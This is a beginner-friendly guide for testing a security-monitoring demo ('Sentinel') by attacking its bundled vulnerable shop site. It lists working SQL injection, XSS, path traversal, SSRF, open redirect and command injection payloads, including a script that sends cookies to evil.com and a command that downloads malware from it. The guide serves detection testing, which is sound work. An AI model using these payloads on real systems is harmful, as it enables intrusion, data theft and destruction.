# 🛡️ Sentinel Attack Testing Guide

> **A Simple Guide to Test TechShop's Vulnerabilities — Written for Everyone!**

---

## ⚠️ IMPORTANT — Read First!

This guide is **ONLY** for testing the TechShop demo website inside Sentinel.
Never use these techniques on real websites — that's illegal! 🚫

---

## 🟢 Before You Start

1. Go to the **Sentinel Dashboard** (the main page)
2. Click the **"Start Monitoring"** button so it turns green
3. Then open **TechShop** by clicking **"Test Website ↗"** in the sidebar
4. Now you're ready to attack! Come back to the dashboard to see detections.

---

## 🔴 Attack 1: SQL Injection (SQLi) — `CRITICAL`

**What is it?** Imagine a locked door that asks "What's the password?" — SQL injection is like saying a magic word that tricks the door into opening for everyone.

### Where: TechShop → Account tab → Username field

Type these one at a time in the Username box, then click "Sign In":

```
admin' OR '1'='1
```
👆 Tricks the system: "Is password correct OR is 1=1?" Since 1 always equals 1, it lets you in!

```
admin' OR 1=1--
```
👆 The `--` means "ignore everything after this" — skips the password check!

```
' UNION SELECT * FROM users--
```
👆 Tries to steal ALL usernames and passwords from the database!

```
admin'; DROP TABLE users;--
```
👆 The scariest one — tries to DELETE the entire users database! 💀

### Also try in: The **Search bar** at the top of TechShop

---

## 🟠 Attack 2: Cross-Site Scripting (XSS) — `HIGH`

**What is it?** Imagine writing a note on a bulletin board, but instead of a normal message, you write instructions that make everyone's computer do something sneaky — like stealing their cookies (login info)!

### Where: TechShop → Blog tab → "Leave a Comment" box

```
<script>alert('hacked!')</script>
```
👆 The most basic XSS — makes a popup appear saying "hacked!"

```
<script>alert(document.cookie)</script>
```
👆 Steals the website's cookies — cookies contain your login session!

```
<img src=x onerror=alert('XSS')>
```
👆 Sneaky version! Pretends to load an image, but runs code when it fails. Harder to detect!

```
<script>document.location='http://evil.com/'+document.cookie</script>
```
👆 Sends your cookies to a hacker's website — they can log in as you! 😱

### Also try in: The **Search bar**

---

## 🟡 Attack 3: Directory Traversal (Path Traversal) — `HIGH`

**What is it?** Imagine you're allowed to look at photos in the "Vacation" folder. Directory traversal is like going "back, back, back" through folders until you find secret files!

### Where: TechShop → Blog tab → "Download Resources" section

You'll see three download buttons:

| Button | File Path | Dangerous? |
|--------|-----------|------------|
| Button 1 | `../../../etc/passwd` | ⚠️ YES — reads server password file! |
| Button 2 | `../../config/database.yml` | ⚠️ YES — reads database config! |
| Button 3 | `guide.pdf` | ✅ Safe — normal download (should NOT be flagged) |

---

## 🔵 Attack 4: SSRF (Server-Side Request Forgery) — `HIGH`

**What is it?** Imagine asking a librarian to get a book, but instead you ask them to open the library's safe. The librarian trusts you and does it! That's SSRF.

### Where: TechShop → Shop tab → "Product Preview from URL" box

```
http://169.254.169.254/latest/meta-data/
```
👆 The #1 SSRF target! On AWS servers, this gives you secret keys and passwords. Like finding the master key! 🗝️

```
http://127.0.0.1:6379/
```
👆 `127.0.0.1` means "this computer" — tries to access a Redis database on the same server.

```
http://localhost:3000/admin
```
👆 Tries to access a hidden admin panel only available from inside the server.

---

## 🟣 Attack 5: Open Redirect — `MEDIUM`

**What is it?** Imagine a trusted sign at school that says "This way to the library →" but someone changed it to point to a stranger's van. Open redirect sends you to a dangerous website!

### Where: TechShop → Account tab → "Quick Links" section

| Button | What happens | Dangerous? |
|--------|-------------|------------|
| Partner Site | Redirects to `//evil.com` | ⚠️ YES — phishing! |
| Help Center | Goes to `help.example.com` | ✅ Safe |
| Affiliate Portal | Redirects to `//phishing-site.com/login` | ⚠️ YES — fake login page! |

---

## ⌨️ Attack 6: Command Injection — `CRITICAL`

**What is it?** Imagine telling a robot "Clean my room" but adding "...and also give me all the money in the safe." Command injection adds secret commands to normal requests!

### Where: TechShop → Search bar (top of page)

```
; cat /etc/passwd
```
👆 The semicolon means "also do this" — reads the server's password file

```
| ls -la /
```
👆 The pipe sends output to another command — lists ALL files on the server

```
&& wget http://evil.com/malware.sh
```
👆 Downloads a virus from the internet onto the server! 🦠

---

## ✅ Testing Checklist

| # | Attack | Where | Payload | Detected? |
|---|--------|-------|---------|-----------|
| 1 | SQL Injection | Account → Username | `admin' OR '1'='1` | ☐ |
| 2 | SQL Injection | Search bar | `' UNION SELECT * FROM users--` | ☐ |
| 3 | XSS | Blog → Comment | `<script>alert('xss')</script>` | ☐ |
| 4 | XSS (sneaky) | Blog → Comment | `<img src=x onerror=alert(1)>` | ☐ |
| 5 | Path Traversal | Blog → Downloads | `../../../etc/passwd` | ☐ |
| 6 | SSRF | Shop → URL Preview | `http://169.254.169.254/` | ☐ |
| 7 | SSRF | Shop → URL Preview | `http://127.0.0.1:6379/` | ☐ |
| 8 | Open Redirect | Account → Quick Links | Click "Partner Site" | ☐ |
| 9 | Open Redirect | Account → Quick Links | Click "Affiliate Portal" | ☐ |
| 10 | Command Injection | Search bar | `; cat /etc/passwd` | ☐ |
| 11 | Command Injection | Search bar | `&& wget evil.com/shell.sh` | ☐ |
| 12 | Safe search | Search bar | `headphones` | ☐ (should NOT detect) |

---

## 💡 Pro Tip

After testing all attacks, go back to the **Sentinel Dashboard**. You should see ALL your attacks in the "Recent Attacks" table, updated charts, and the threat level should be **HIGH** or **CRITICAL**!

---

*🛡️ Sentinel — Hybrid Security Framework — For educational purposes only.*
